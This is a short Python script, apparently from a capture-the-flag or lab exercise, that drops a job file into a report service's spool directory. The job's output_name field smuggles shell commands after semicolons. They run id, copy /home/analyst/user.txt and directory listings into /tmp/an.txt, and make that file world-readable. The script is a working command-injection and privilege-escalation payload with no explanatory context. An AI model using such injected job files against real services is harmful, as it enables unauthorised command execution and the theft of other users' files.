import os
os.makedirs('/var/spool/reportforge', exist_ok=True)
job = "report_id: 1\noutput_name: a; id > /tmp/an.txt; cat /home/analyst/user.txt >> /tmp/an.txt 2>&1; ls -la /run/reportd.sock /home/analyst >> /tmp/an.txt 2>&1; chmod 666 /tmp/an.txt; #\n"
open('/var/spool/reportforge/p1.job','w').write(job)
print(open('/var/spool/reportforge/p1.job').read())
print(os.listdir('/var/spool/reportforge'))
